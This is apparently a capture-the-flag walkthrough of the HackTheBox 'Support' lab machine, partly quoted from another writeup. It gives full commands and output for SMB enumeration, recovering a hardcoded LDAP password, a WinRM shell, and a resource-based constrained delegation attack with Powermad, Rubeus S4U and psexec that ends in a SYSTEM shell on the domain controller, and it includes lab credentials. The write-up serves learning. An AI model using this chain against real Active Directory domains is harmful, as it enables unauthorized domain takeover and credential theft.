## Step 1 — Nmap Scan

![Support screenshot](images/01.png)

```bash
nmap -sCV 10.129.64.50
```

> [!info] Result
> Same fingerprint as before: LDAP (389/3268), Kerberos (88), SMB (445), WinRM (5985) — confirms this is `support.htb`'s Domain Controller.

---

## Step 2 — SMB Enumeration (using `nxc`, the modern alias for netexec)

> **Shares and directory objects** — A file share organizes files and folders. Active Directory organizes objects such as user accounts, groups and computers. The share listing here and the directory records later in the write-up describe different things, even when the same name appears in both. [Source: Microsoft: Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/virtual-dc/active-directory-domain-services-overview)

![Support screenshot](images/02.png)

```bash
nxc smb support.htb -u 'guest' -p '' --shares
```

> [!tip] Note
> `nxc` is simply the short command alias for **NetExec** (the modern successor to CrackMapExec) — functionally identical to typing `netexec`.

> [!success] Result
> Anonymous guest access confirmed. The `support-tools` share (non-default) is visible again — same target file as before.

---

## Step 3 — Downloading `UserInfo.exe.zip`

![Support screenshot](images/03.png)

```bash
smbclient //support.htb/support-tools -U "guest" -p ""
get UserInfo.exe.zip
```

---

## Step 4 — Decompiling via Command-Line Tool + grep (Alternative to ILSpy GUI)

![Support screenshot](images/04.png)

Instead of opening the ILSpy graphical application, a **command-line decompiler** (e.g. `ilspycmd`) was used to dump the full C# source tree to disk, then `grep` was used to instantly search across all files for security-relevant keywords:

```bash
grep -RniE 'Password|ConnectionString|DirectoryEntry|NetworkCredential|Aes|ProtectedData' reverse_userinfo
```

> [!tip] Why This Is Faster
> Rather than manually clicking through classes in a GUI decompiler, grepping across the entire decompiled source for keywords like `Password`, `DirectoryEntry` (LDAP-related), and `ProtectedData` (encryption-related) instantly surfaces the exact files that matter — in this case `LdapQuery.cs` and `Protected.cs` — without needing to browse the whole assembly tree.

> [!success] Result
> Found the same code as before:
> - `LdapQuery.cs` — binds to `LDAP://support.htb` as `support\ldap`
> - `Protected.cs` — contains the XOR-encrypted password and the `getPassword()` decryption routine

---

## Step 5 — Reading the Encrypted Password and Key

![Support screenshot](images/05.png)

```bash
cat Protected.cs
```

> [!info] Extracted Values
> ```csharp
> private static string enc_password = "0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E";
> private static byte[] key = Encoding.ASCII.GetBytes("armando");
> ```
> Same encryption logic as the official writeup: Base64-decode → XOR with `"armando"` (cycled) → XOR with `0xDF` (223) on every byte.

---

## Step 6 — Decrypting with CyberChef (Alternative to a Python Script)

Instead of writing a Python script, the **CyberChef** web tool was used to build a decoding "recipe":

1. **From Base64** — decodes the Base64 string into raw bytes
2. **XOR** with key `armando` (UTF8) — reverses the first XOR layer
3. **XOR** with key `DF` (HEX) — reverses the second XOR layer (the `0xDF` constant)

> [!success] Result
> Output: `nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz`
>
> This matches exactly what the Python script produced in the official writeup — CyberChef is simply a **visual, no-code alternative** for building byte-manipulation pipelines (Base64 decode, XOR, AES, hashing, etc.) without writing any script.

---

## Step 7 — LDAP Enumeration with the Decrypted Credential

```bash
ldapsearch -x -H ldap://support.htb -D 'ldap@support.htb' -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' -b "DC=support,DC=htb" "(cn=Remote Management Users)"
```

> [!success] Result
> Confirms the `Remote Management Users` group contains `CN=support,CN=Users,DC=support,DC=htb` — meaning the `support` user is allowed to connect via WinRM.

---

## Step 8 — Finding the `support` User's Password in the `info` Field

```bash
ldapsearch -x -H ldap://support.htb -D 'ldap@support.htb' -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' -b "DC=support,DC=htb" "(sAMAccountName=support)"
```

> [!success] Result
> ```
> info: Ironside47pleasure40Watchful
> memberOf: CN=Shared Support Accounts,CN=Users,DC=support,DC=htb
> memberOf: CN=Remote Management Users,CN=Builtin,DC=support,DC=htb
> ```
> The `info` attribute (a free-text AD field, often misused to store notes/passwords) reveals the `support` user's actual login password.

---

## Step 9 — WinRM Shell as `support` and User Flag

```bash
evil-winrm -i support.htb -u 'support.htb\support' -p 'Ironside47pleasure40Watchful'
```

```powershell
cd Desktop
cat user.txt
```

> [!success] Result
> `REDACTED` — user flag captured, confirming this reaches the same foothold as the official writeup.

---

## Step 10 — BloodHound Data Collection (Python Collector, Alternative to SharpHound.exe)

Instead of uploading and running `SharpHound.exe` on the target Windows box (as the official writeup does), the **Python-based collector** (`bloodhound-python`) was run remotely from the attacking Kali machine — no need to upload anything to the target at all:

```bash
bloodhound-python -d support.htb -u support -p Ironside47pleasure40Watchful -c all --zip -ns 10.129.64.50
```

> [!tip] Why This Is Useful
> `bloodhound-python` performs all the same LDAP/SMB/RPC enumeration as `SharpHound.exe`, but runs entirely from the Linux attack box — no binary needs to be uploaded to the target, which is stealthier and avoids leaving `SharpHound.exe` artifacts on disk.

> [!success] Result
> ```
> INFO: Found 21 users
> INFO: Found 53 groups
> INFO: Found 2 gpos
> INFO: Compressing output into 20260721115716_bloodhound.zip
 
## I have password and username, so it's time to login in to user called "**support**" by using **evil-winrm**.

![Support screenshot](images/06.png)

```bash
evil-winrm -u support -p 'Ironside47pleasure40Watchful' -i support.htb
```

>[!tip] **Now I have to upload tools that I need to do privilege escalation.**
>- Powermad
>- PowerVeiw
>- Rubeus

  
![Support screenshot](images/07.png)

```bash
. ./Powermad.ps1
```

>[!quote]  First, if an attacker does not control an account with an SPN set, Kevin Robertson's Powermad project can be used to add a new attacker-controlled computer account:

>[!info] **SPN (Service Principal Name)** is a unique identifier associated with an account (either a user or a computer) in Active Directory. It tells Kerberos which service is running under which account. For example: `cifs/dc.support.htb`, `HTTP/webserver.htb`, and so on.


![Support screenshot](images/08.png)

```powershell
New-MachineAccount -MachineAccount FAKE-COMP01 -Password $(ConvertTo-SecureString 'Password123' -AsPlainText -Force)
```

>[!warning] 
>[+] Machine account FAKE-COMP01 added. 
>**Asnwer has to be like this**

```powershell
Get-ADComputer -identity FAKE-COMP01

DistinguishedName : CN=FAKE-COMP01,CN=Computers,DC=support,DC=htb
DNSHostName       : FAKE-COMP01.support.htb
Enabled           : True
Name              : FAKE-COMP01
ObjectClass       : computer
ObjectGUID        : ac77b21c-46d1-4a46-8b8f-0158659d2c84
SamAccountName    : FAKE-COMP01$
SID               : S-1-5-21-1677581083-3380853377-188903654-6101
UserPrincipalName :
```
**The result shows that the new account was actually created.** 

---

```powershell
Set-ADComputer -Identity DC -PrincipalsAllowedToDelegateToAccount FAKE-COMP01$
```

>[!quote] This is the **most important step of the attack**. This command tells the Domain Controller (`DC`): _“Allow the FAKE-COMP01$ computer to act on my behalf (as the DC).”

---

```powershell
Get-ADComputer -Identity DC -Properties PrincipalsAllowedToDelegateToAccount
```

>[!quote] **This confirms that the DC has now allowed `FAKE-COMP01$` to perform Kerberos delegation on its behalf.**

## Viewing the Raw Attribute Value

```powershell
Get-DomainComputer DC | select msds-allowedtoactonbehalfofotheridentity
```

> [!info] Result
> `{1, 0, 4, 128...}` — this is a raw byte array (binary data) and cannot be read directly, because it is stored in **Security Descriptor** format.

>[!quote]  `Security Descriptor` — a data structure in Windows and Active Directory that defines **who can do what** to each object (such as a file, folder, registry key, AD object, etc.).
---


## Capturing the Bytes into a Variable

```powershell
$RawBytes = Get-DomainComputer DC -Properties 'msds-allowedtoactonbehalfofotheridentity' | select -expand msds-allowedtoactonbehalfofotheridentity
```

> [!tip] Note
> This time, `-expand` worked and the raw bytes were successfully stored in the `$RawBytes` variable (in the earlier attempt, the missing hyphen in the attribute name caused this to fail).

---

## Converting the Bytes into a Readable Object

```powershell
$Descriptor = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $RawBytes, 0
```

This converts the raw bytes into a .NET `RawSecurityDescriptor` class object — now it can be read and inspected.

---

## Displaying the Descriptor

![Support screenshot](images/09.png)

```powershell
$Descriptor
```

> [!info] Result
> Shows general information, including:
> `DiscretionaryAcl : {System.Security.AccessControl.CommonAce}` — indicating there is one ACE (Access Control Entry) inside.

---

## Inspecting ACL Details (Most Important Verification)

![Support screenshot](images/10.png)


```powershell
$Descriptor.DiscretionaryAcl
```

> [!success] Result
> ```
> AceQualifier       : AccessAllowed
> AccessMask         : 983551
> SecurityIdentifier : S-1-5-21-1677581083-3380853377-188903654-6101
> AceType            : AccessAllowed
> ```

> [!important] Key Takeaway
> The most important detail here is the `SecurityIdentifier` value: `S-1-5-21-...-6101`. This is **exactly the same SID** as `FAKE-COMP01` (seen back in Step 4).
> 
> This confirms that the DC object's access control list now contains an explicit **"AccessAllowed"** entry for `FAKE-COMP01$` — meaning the RBCD delegation is correctly configured.
> 


## Calculating the Password Hash for FAKE-COMP01$

![Support screenshot](images/11.png)

```powershell
.\Rubeus.exe hash /password:Password123 /user:FAKE-COMP01$ /domain:support.htb
```

This command calculates the Kerberos password hashes for the `FAKE-COMP01$` account, using the password we set earlier (`Password123`). We need this hash because the next step (S4U attack) requires proof of the account's identity — instead of a plaintext password, Rubeus accepts a Kerberos key hash.

> [!success] Result
> ```
> [*] Input password       : Password123
> [*] Input username       : FAKE-COMP01$
> [*] Input domain         : support.htb
> [*] Salt                 : SUPPORT.HTBhostfake-comp01.support.htb
> [*]     rc4_hmac         : REDACTED
> [*]     aes128_cts_hmac_sha1 : REDACTED
> [*]     aes256_cts_hmac_sha1 : FF7BA224B544AA97002B2BEE94EADBA7855EF81A1E05B7EB33D4BCD55807FF53
> [*]     des_cbc_md5      : 5B045E854358687C
> ```

> [!important] Key Takeaway
> Rubeus calculates hashes in multiple encryption formats (RC4, AES128, AES256, DES). For this attack we only need the **`rc4_hmac`** value — this is the one used in the next step (S4U request) to authenticate as `FAKE-COMP01$`.

---

## Performing the S4U Attack (S4U2self + S4U2proxy)

![Support screenshot](images/12.png)

```powershell
.\Rubeus.exe s4u /user:FAKE-COMP01$ /rc4:REDACTED /impersonateuser:Administrator /msdsspn:cifs/dc.support.htb /domain:support.htb /ptt
```

This single command performs the entire S4U (Service-for-User) chain:

- **`/user:FAKE-COMP01$`** — the attacker-controlled computer account we created
- **`/rc4:...`** — the RC4 hash we just calculated, used to authenticate as `FAKE-COMP01$`
- **`/impersonateuser:Administrator`** — the privileged user we want to impersonate
- **`/msdsspn:cifs/dc.support.htb`** — the target service (SPN) on the DC we want a ticket for
- **`/ptt`** — "Pass The Ticket": automatically injects the resulting ticket into the current logon session

> [!info] What Happens Internally
> 1. **TGT Request** — Rubeus first requests a normal Ticket Granting Ticket for `FAKE-COMP01$` using its hash.
>    ```
>    [+] TGT request successful!
>    ```
> 2. **S4U2self** — `FAKE-COMP01$` requests a service ticket *to itself*, but on behalf of the Administrator (this is allowed because any account can request S4U2self tickets for any user).
>    ```
>    [+] S4U2self success!
>    [*] Got a TGS for 'Administrator' to 'FAKE-COMP01$@SUPPORT.HTB'
>    ```
> 3. **S4U2proxy** — Using the S4U2self ticket, `FAKE-COMP01$` now requests a ticket for the actual target service (`cifs/dc.support.htb`), impersonating Administrator. This step only succeeds because of the RBCD configuration we set up earlier (the DC's `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute trusts `FAKE-COMP01$` to do this).
>    ```
>    [*] Impersonating user 'Administrator' to target SPN 'cifs/dc.support.htb'
>    [+] S4U2proxy success!
>    [+] Ticket successfully imported!
>    ```

> [!success] Final Result
> `[+] Ticket successfully imported!` confirms that a valid Kerberos ticket for **Administrator** targeting the **`cifs/dc.support.htb`** service has been generated and injected directly into the current session via `/ptt`.
>
> This ticket can now be extracted (base64 blob under the final `S4U2proxy success!` section), converted to `.ccache` format, and used with Impacket's `psexec.py` to get a shell as `NT AUTHORITY\SYSTEM` on the Domain Controller.

---
 
 ## **Remote Use — Passing the Ticket**

I'll grab the last ticket `Rubeus` generated, and copy it back to my machine, saving it as `ticket.kirbi.b64`, making sure to remove all spaces.

I'll base64 decode it into `ticket.kirbi`:

```bash
oxdf@hacky$ base64 -d ticket.kirbi.b64 > ticket.kirbi
```

> [!info] What This Does
> The ticket Rubeus prints out is base64-encoded text. Decoding it produces the raw binary **`.kirbi`** file — the standard format Windows Kerberos tickets are stored/transmitted in (`.kirbi` = Kirbi file format used by Mimikatz/Rubeus).

---

Now I need to convert it to a format that Impacket can use:

```bash
oxdf@hacky$ ticketConverter.py ticket.kirbi ticket.ccache
Impacket v0.9.25.dev1+20220119.101925.12de27dc - Copyright 2021 SecureAuth Corporation

[*] converting kirbi to ccache...
[+] done
```

> [!tip] Why This Conversion Is Needed
> `.kirbi` is the Windows-native ticket format, while Linux/Impacket tools expect Kerberos tickets in the **`.ccache`** (credential cache) format used by MIT Kerberos. `ticketConverter.py` simply repackages the same ticket data into the format Impacket's tools understand — no cryptographic operation happens here, just a container format change.

---

## Getting a Shell

I can use this to get a shell using `psexec.py`:

```bash
oxdf@hacky$ KRB5CCNAME=ticket.ccache psexec.py support.htb/administrator@dc.support.htb -k -no-pass
Impacket v0.9.25.dev1+20220119.101925.12de27dc - Copyright 2021 SecureAuth Corporation

[*] Requesting shares on dc.support.htb.....
[*] Found writable share ADMIN$
[*] Uploading file aXlgPfYK.exe
[*] Opening SVCManager on dc.support.htb.....
[*] Creating service lyPY on dc.support.htb.....
[*] Starting service lyPY.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.20348.405]
(c) Microsoft Corporation. All rights reserved.

C:\Windows\system32>
```

> [!info] Flags Explained
> - **`KRB5CCNAME=ticket.ccache`** — environment variable telling Kerberos-aware tools where to find the credential cache (our forged Administrator ticket)
> - **`-k`** — tells Impacket to use Kerberos authentication instead of NTLM
> - **`-no-pass`** — no password is provided, since authentication relies entirely on the Kerberos ticket already loaded via `KRB5CCNAME`

> [!success] What `psexec.py` Does Behind the Scenes
> 1. Authenticates to `dc.support.htb` **as Administrator**, using the Kerberos ticket instead of a password
> 2. Uploads a small service executable (`aXlgPfYK.exe`) to the writable **`ADMIN$`** share
> 3. Uses the **Service Control Manager (SVCManager)** to remotely create and start a Windows service pointing to the uploaded executable
> 4. That service spawns a **SYSTEM-level command shell**, piped back over the network — this is the classic `psexec` remote execution technique

---

## Capturing the Flag

And grab `root.txt`:

```powershell
C:\Users\Administrator\Desktop> type root.txt
f319ce3e************************
```

> [!success] Final Result
> Full domain compromise confirmed — a shell is obtained as `NT AUTHORITY\SYSTEM` / Administrator on the Domain Controller, and the root flag is retrieved from `C:\Users\Administrator\Desktop\root.txt`, completing the RBCD attack chain end-to-end: **GenericAll → fake computer account → RBCD config → S4U2self/S4U2proxy → forged Administrator ticket → PtT → SYSTEM shell**.